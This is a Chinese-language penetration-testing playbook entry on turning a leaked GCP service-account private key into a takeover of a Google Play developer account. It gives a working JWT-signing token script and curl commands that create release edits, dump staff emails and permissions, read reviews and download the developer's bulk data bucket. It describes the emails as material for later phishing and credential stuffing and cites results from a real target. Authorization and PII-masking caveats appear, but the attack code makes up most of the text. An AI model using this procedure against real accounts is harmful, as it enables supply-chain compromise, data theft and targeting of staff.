# GCP 服务账号 play-publisher 私钥 → OAuth token → Google Play 开发者账号接管

> 前置条目：凭据常来自应用配置泄露（如 Django DEBUG technical 500 页回显 `PLAY_INTEGRITY_SERVICE_ACCOUNT_JSON`，
> 参见 kb 条目 `django-debug-true-错误预览路由-__error__-lt-status-gt-触发-techn`）。
> 本条只讲**拿到私钥之后如何验证与利用**。

## 一句话

泄露的 `service_account` JSON 里的 `private_key` 可直接自签 RS256 JWT 向
`https://oauth2.googleapis.com/token` 换 `access_token`（JWT Bearer / 2LO，无需浏览器、无需 refresh token）。
若该 SA 被 Play Console 授权为发布者/用户，则同开发者账号下：

- 所有应用可创建 release edit（发版前置写能力）；
- `/androidpublisher/v3/developers/<DEV_ID>/users` 可读 Play 开发者账号的**用户名单、邮箱与逐项权限**
  （含 `CAN_VIEW_FINANCIAL_DATA_GLOBAL` / `CAN_MANAGE_ORDERS_GLOBAL` 等）；
- `/androidpublisher/v3/applications/<pkg>/reviews` 可读真实玩家评论；
- Play 开发者 bulk 桶 `pubsite_prod_<DEV_ID>` 的运营数据对该凭证全开。

## 前置条件

- 一个完整可用的 service account JSON：
  ```json
  {
    "type": "service_account",
    "project_id": "<PROJECT_ID>",
    "private_key_id": "<KEY_ID>",
    "private_key": "-----BEGIN PRIVATE KEY-----\n<REDACTED>\n-----END PRIVATE KEY-----\n",
    "client_email": "play-publisher@<PROJECT_ID>.iam.gserviceaccount.com",
    "client_id": "<CLIENT_ID>",
    "token_uri": "https://oauth2.googleapis.com/token"
  }
  ```
- 能出网访问 `oauth2.googleapis.com`（代理环境用 `--noproxy '*'` 或 requests `trust_env=False`，避免被拦截污染判定）
- 知道至少一个目标包名（`com.<brand>.<app>`），或能从泄露配置/前端/Play 链接推出
- 知道 Play 开发者账号数字 ID（`<DEV_ID>`）：来源可能是 Play Console URL `.../developers/<DEV_ID>`、
  泄露配置、SA 名下权限归属、bulk 桶名 `pubsite_prod_<DEV_ID>`，或下列 users/reviews 报错回显
- 本机时间偏差 < 5 分钟（JWT exp 校验）

## 步骤 1：用私钥自签 JWT 换 access token

`gcp_sa_token.py`：

```python
#!/usr/bin/env python3
# pip install cryptography requests
import json, sys, time, base64, requests
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding

SA = json.load(open(sys.argv[1]))          # 原样 json.loads，不要手工处理 \n
TOKEN_URI = SA.get("token_uri", "https://oauth2.googleapis.com/token")

def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def make_jwt(scope: str) -> str:
    now = int(time.time())
    header = {"alg": "RS256", "typ": "JWT", "kid": SA.get("private_key_id", "")}
    claim = {
        "iss": SA["client_email"],
        "scope": scope,
        "aud": TOKEN_URI,
        "iat": now,
        "exp": now + 3600,               # 不得超过 3600
    }
    signing_input = b".".join([
        b64u(json.dumps(header, separators=(",", ":")).encode()),
        b64u(json.dumps(claim, separators=(",", ":")).encode()),
    ])
    key = serialization.load_pem_private_key(SA["private_key"].encode(), password=None)
    sig = key.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    return signing_input.decode() + "." + b64u(sig)

def get_token(scope="https://www.googleapis.com/auth/cloud-platform"):
    r = requests.post(TOKEN_URI, timeout=30, data={
        "grant_type": "urn:ietf:params:oauth:grant-type:jwt-bearer",
        "assertion": make_jwt(scope),
    }, proxies={"http": None, "https": None})
    print(r.status_code, r.text[:200])
    r.raise_for_status()
    return r.json()["access_token"]

if __name__ == "__main__":
    print(get_token(sys.argv[2] if len(sys.argv) > 2
                    else "https://www.googleapis.com/auth/cloud-platform"))
```

```bash
python3 gcp_sa_token.py sa.json > token.txt
# 判据：HTTP 200 且 {"access_token":"ya29.xxx","expires_in":3599}
export T=$(tail -1 token.txt)
# 自证身份
curl -sS --noproxy '*' https://www.googleapis.com/oauth2/v1/userinfo -H "Authorization: Bearer $T"
# 判据：200 且 email == client_email
```

scope 说明：`cloud-platform` 最省事（可覆盖 androidpublisher 与 storage）；
也可精确用：
`https://www.googleapis.com/auth/androidpublisher https://www.googleapis.com/auth/devstorage.read_only https://www.googleapis.com/auth/firebase`。
实测：cloud-platform 单一 scope 即可通过 androidpublisher 与 storage 全部校验。

## 步骤 2：证明对 Play 开发者账号的写能力（发版前置）

```bash
# 创建 edit（不 commit，不产生线上变更）
curl -sS --noproxy '*' -X POST \
  "https://androidpublisher.googleapis.com/androidpublisher/v3/applications/<PACKAGE_NAME>/edits" \
  -H "Authorization: Bearer $T" -H "Content-Type: application/json" -d '{}'
```

命中判据：
```json
{"id":"03144862482649490018","expiryTimeSeconds":"1794080608"}
```

- `id` 存在 = 该 SA 对该包有发布者写权限（edit 是上传 APK/AAB、改 track、commit 的前置对象）。
- 对同一开发者账号下的**其他包名**重复一次，若同样 200，则整账号所有应用可用（本目标两个包均返回 200）。
- 边界声明：创建 edit 只证明权限，**未上传、未 commit、未发布**；要真正发版还需
  `edits/<editId>/bundles`（上传）+ `edits/<editId>/tracks/<track>`（分配）+ `edits/<editId>:commit`。
  不要在没有授权的情况下 commit。

## 步骤 2b：读 Play 开发者账号用户名单与权限（归因到具体人员）

```bash
DEV_ID=<开发者账号数字ID>
curl -sS --noproxy '*' -G \
  "https://androidpublisher.googleapis.com/androidpublisher/v3/developers/$DEV_ID/users" \
  --data-urlencode "page_size=-1" \
  -H "Authorization: Bearer $T" -o play_users.json
jq '.users|length' play_users.json
jq -r '.users[] | [.email, (.developerAccountPermissions // [] | join("|"))] | @tsv' play_users.json
```

判据：200 + `users` 数组非空；每条含 `email`、`accessState`、`developerAccountPermissions`、
`grantedDeveloperConsoleAccess` 等。典型收益：
- 拿到全部管理员/财务/客服邮箱（后续钓鱼、撞库、凭据复用）；
- 看到 `CAN_VIEW_FINANCIAL_DATA_GLOBAL`、`CAN_MANAGE_ORDERS_GLOBAL`（订单/退款）、`CAN_MANAGE_PUBLIC_APKS`
  等权限分布，用于判断该 SA 能读到哪些财务/订单面数据；
- 该 SA 自身通常也在列表里，并列出全部 17 项权限。

注意：邮箱属 PII/客户信息，落库/汇报时打码，只保留域名结构与权限结论。

## 步骤 2c：读应用真实玩家评论

```bash
curl -sS --noproxy '*' \
  "https://androidpublisher.googleapis.com/androidpublisher/v3/applications/<PACKAGE_NAME>/reviews?maxResults=10" \
  -H "Authorization: Bearer $T" -o reviews.json
jq -r '.reviews[0].comments[0].userComment.text' reviews.json
```

判据：200 + `reviews[]` 非空，`userComment.text` 为真实用户文本（可含提现/客服投诉，是业务侧佐证）。
等价于 Play Console → 评分和评论，无需登录控制台。

## 步骤 3：读开发者 bulk 数据桶（运营数据面）

桶名固定规则：`pubsite_prod_<DEVELOPER_ACCOUNT_ID>`（Play Console 的开发者账号数字 ID）。

```bash
DEV=pubsite_prod_<DEV_ID>
# 列对象
curl -sS --noproxy '*' \
  "https://storage.googleapis.com/storage/v1/b/$DEV/o?maxResults=1000" \
  -H "Authorization: Bearer $T" -o objects.json
jq -r '.items[].name' objects.json | head
jq '.items|length' objects.json

# 对照：不带 Authorization 应 401（证明数据面非公开）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "https://storage.googleapis.com/storage/v1/b/$DEV/o?maxResults=1"

# 下载单个对象（对象名里的 / 必须 URL 编码成 %2F）
curl -sS --noproxy '*' \
  "https://storage.googleapis.com/storage/v1/b/$DEV/o/reviews%2Freviews_<PACKAGE>_202611.csv?alt=media" \
  -H "Authorization: Bearer $T"
```

典型对象布局：
```
reviews/reviews_<pkg>_YYYYMM.csv
stats/installs/installs_<pkg>_YYYYMM_overview.csv
stats/crashes/crashes_<pkg>_YYYYMM_overview.csv
stats/ratings/ratings_<pkg>_YYYYMM_overview.csv
stats/store_performance/store_performance_<pkg>_YYYYMM.csv
```

判据：list 200 且 `items` 非空（本目标 86 个对象）；匿名同 URL 401；`?alt=media` 能拿到 CSV 正文
（本目标 reviews CSV 21368 字节）。

## 步骤 4：边界判定（避免高估）

```bash
# v3 API：项目级权限探测
curl -sS --noproxy '*' -X POST \
  "https://cloudresourcemanager.googleapis.com/v3/projects/<PROJECT_ID>:testIamPermissions" \
  -H "Authorization: Bearer $T" -H "Content-Type: application/json" \
  -d '{"permissions":["resourcemanager.projects.get","resourcemanager.projects.getIamPolicy"]}'
# 或 v1：projects/<PROJECT_NUMBER>:testIamPermissions 传广谱权限清单
```

逐个探测管理面是否启用/有权限：

```bash
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' \
  "https://secretmanager.googleapis.com/v1/projects/<PROJECT_ID>/secrets" -H "Authorization: Bearer $T"
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' \
  "https://sqladmin.googleapis.com/v1/projects/<PROJECT_ID>/instances" -H "Authorization: Bearer $T"
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' \
  "https://firebasedatabase.googleapis.com/v1beta/projects/<PROJECT_ID>/locations" -H "Authorization: Bearer $T"
```

- `200 {}`（v3 testIamPermissions 空对象）= **零项目级 IAM 权限**：Play 权限来自 Play Console 侧的用户授权，
  不代表能读 Cloud SQL/Secret Manager/源码仓库/备份。此时不要把影响面写成「拿下 GCP 项目」。
- `403 SERVICE_DISABLED` = 对应管理面 API 未启用，同样不构成权限。
- 返回非空权限列表 = 逐项验证（`gcloud auth activate-service-account` + 对应 list 命令），影响面另算。

## 判据汇总

| 检查 | 成立 | 不成立 |
|---|---|---|
| token 交换 | 200 + `access_token` | 400 `invalid_grant` |
| 身份自证 | userinfo email == client_email | email 不符 |
| Play 写权限 | edits 200 + `id` | 403 `PERMISSION_DENIED` |
| 开发者用户名单 | users 200 + 数组非空 | 403 / 空数组 |
| 玩家评论 | reviews 200 + reviews[] | 403 |
| bulk 数据桶 | list 200 + items，匿名 401 | 403 / 401 |
| GCP 项目 IAM | testIamPermissions 非空 | `{}` 空对象 / SERVICE_DISABLED |

## 常见失败原因

1. **`400 invalid_grant: Invalid JWT Signature`**
   - `private_key` 从页面/日志复制时 `\n` 被展开或截断；必须保留原始 JSON 转义并 `json.loads`。
   - `private_key_id` 与 `private_key` 不配对（拼了两个不同密钥）。
2. **`400 invalid_grant: Invalid grant: account not found`** → `client_email` 拼错或 SA 已删除。
3. **`400 invalid_grant: Invalid JWT: Token must be ... exp`** → 本机时钟偏差 > 5 分钟，`ntpdate`/`timedatectl` 校准。
4. **`403 PERMISSION_DENIED` 打 edits/users/reviews** → SA 没被邀进 Play Console 或被撤销；与 GCP IAM 无关。
5. **`403 SERVICE_DISABLED` / accessNotConfigured** → 项目没启用 `androidpublisher.googleapis.com`；
   Play 权限类失败通常不是这个。
6. **storage list 403** → 桶 ACL/对象级权限没给该 SA；但也可能是桶名（DEV_ID）写错，先确认开发者账号数字 ID。
7. **users/reviews 404** → `<DEV_ID>` 不是该 SA 有权访问的开发者账号，或包名不属于该账号。
8. **代理污染**：本机系统代理可能返回 5xx/空体，务必 `--noproxy '*'` 或 `requests(trust_env=False)`，
   并保留原始响应落盘。

## 影响面怎么写（防止夸大）

- 可写：Play 开发者账号发版链路（上传/发布前置）→ **供应链风险**（能向真实用户推新版本）。
- 可读：Play 开发者账号用户名单与权限（人员面）、应用真实玩家评论、开发者 bulk 桶全量运营数据。
- 可能可写（视权限）：订单管理 `CAN_MANAGE_ORDERS_GLOBAL`（退款/订单操作）——只声明权限存在，**未实测变更**。
- 不可读（本目标实测）：Cloud SQL、Secret Manager、源码仓库、Compute/GKE/Run、备份 —— `testIamPermissions` 空、
  管理面 API `SERVICE_DISABLED`。
- 结论口径：写「Play 开发者账号发布权限 + 开发者数据外泄」，**不要**写「GCP 项目沦陷」。
